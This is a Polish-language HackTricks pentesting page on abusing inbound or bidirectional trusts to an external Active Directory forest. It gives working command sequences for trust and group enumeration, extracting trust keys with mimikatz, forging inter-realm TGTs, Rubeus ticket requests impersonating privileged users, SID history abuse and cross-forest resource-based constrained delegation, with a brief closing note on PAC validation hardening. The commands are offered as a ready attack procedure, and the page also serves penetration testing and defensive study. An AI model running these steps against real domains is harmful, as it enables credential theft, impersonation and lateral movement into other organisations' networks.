# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Zewnętrzna domena lasu — jednokierunkowe (przychodzące) lub dwukierunkowe

{{#include ../../banners/hacktricks-training.md}}

W tym scenariuszu domena zewnętrzna ufa Twojej domenie (lub obie domeny ufają sobie nawzajem), więc możesz uzyskać do niej pewien poziom dostępu.

## <span class="translation-source-anchor" id="enumeration"></span>Rozpoznanie

Przede wszystkim musisz **wyliczyć** **relację zaufania**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` pozwalają szybko sprawdzić, czy ścieżki nadużyć między lasami (RBCD, SIDHistory) prawdopodobnie zadziałają bez dodatkowych wymagań wstępnych.<sup>[[2]](#references)</sup>

Podczas wcześniejszego wyliczania ustalono, że użytkownik **`crossuser`** należy do grupy **`External Admins`** , która ma **dostęp administratora** do **kontrolera domeny zewnętrznej domeny**.

## <span class="translation-source-anchor" id="initial-access"></span>Dostęp początkowy

Jeśli **nie udało Ci się** znaleźć **specjalnego** dostępu użytkownika w drugiej domenie, nadal możesz wrócić do metodyki AD i spróbować **eskalować uprawnienia z nieuprzywilejowanego konta** (na przykład za pomocą kerberoastingu):

Możesz użyć **funkcji Powerview** , aby **wyliczyć** **drugą domenę** , używając parametru `-Domain`, na przykład:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Podszywanie się

### <span class="translation-source-anchor" id="logging-in"></span>Logowanie

Korzystając ze standardowej metody i poświadczeń użytkownika mającego dostęp do domeny zewnętrznej, powinno być możliwe uzyskanie dostępu do:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Nadużycie historii identyfikatorów SID

Możesz również nadużyć [**historii identyfikatorów SID**](sid-history-injection.md) w ramach relacji zaufania między lasami.

Jeśli użytkownik zostanie przeniesiony **z jednego lasu do drugiego** i **filtrowanie identyfikatorów SID nie jest włączone**, możliwe staje się **dodanie identyfikatora SID z drugiego lasu**, a ten **identyfikator SID** zostanie **dodany** do **tokena użytkownika** podczas uwierzytelniania **w ramach relacji zaufania**.

> [!WARNING]
> Przypominamy, że klucz podpisywania można uzyskać za pomocą
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Możesz **podpisać** **zaufanym** kluczem **bilet TGT podszywający się** pod użytkownika bieżącej domeny.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Pełna metoda podszywania się pod użytkownika

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD między lasami, gdy kontrolujesz konto komputera w zaufanym lesie (bez filtrowania SID / uwierzytelniania selektywnego)

Jeśli Twój podmiot zagraniczny (FSP) należy do grupy, która może zapisywać obiekty komputerów w zaufanym lesie (np. `Account Operators` lub niestandardowej grupy aprowizacyjnej), możesz skonfigurować **delegowanie ograniczone oparte na zasobach** na hoście docelowym w tym lesie i podszyć się tam pod dowolnego użytkownika:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Działa to tylko wtedy, gdy **SelectiveAuthentication jest wyłączone** , a **filtrowanie SID** nie usuwa kontrolowanego przez Ciebie identyfikatora SID. To szybka ścieżka ruchu bocznego, która pozwala uniknąć fałszowania SIDHistory i często jest pomijana podczas przeglądów relacji zaufania.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Wzmocnienie walidacji PAC

Aktualizacje walidacji podpisu PAC dla **CVE-2024-26248**/**CVE-2024-29056** wprowadzają wymóg podpisywania biletów między lasami. W **trybie zgodności** spreparowane ścieżki między domenami lasów z użyciem PAC/SIDHistory/S4U mogą nadal działać na niezałatanych kontrolerach domeny. W **trybie wymuszania** niepodpisane lub zmodyfikowane dane PAC przekraczające granicę zaufania między lasami są odrzucane, chyba że posiadasz również klucz zaufania docelowego lasu. Nadpisania w rejestrze (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) mogą osłabić te zabezpieczenia, dopóki są dostępne.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Microsoft KB5037754 – zmiany weryfikacji PAC dotyczące CVE-2024-26248 i CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Specyfikacja MS-PAC – szczegóły filtrowania identyfikatorów SID i przekształcania oświadczeń](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
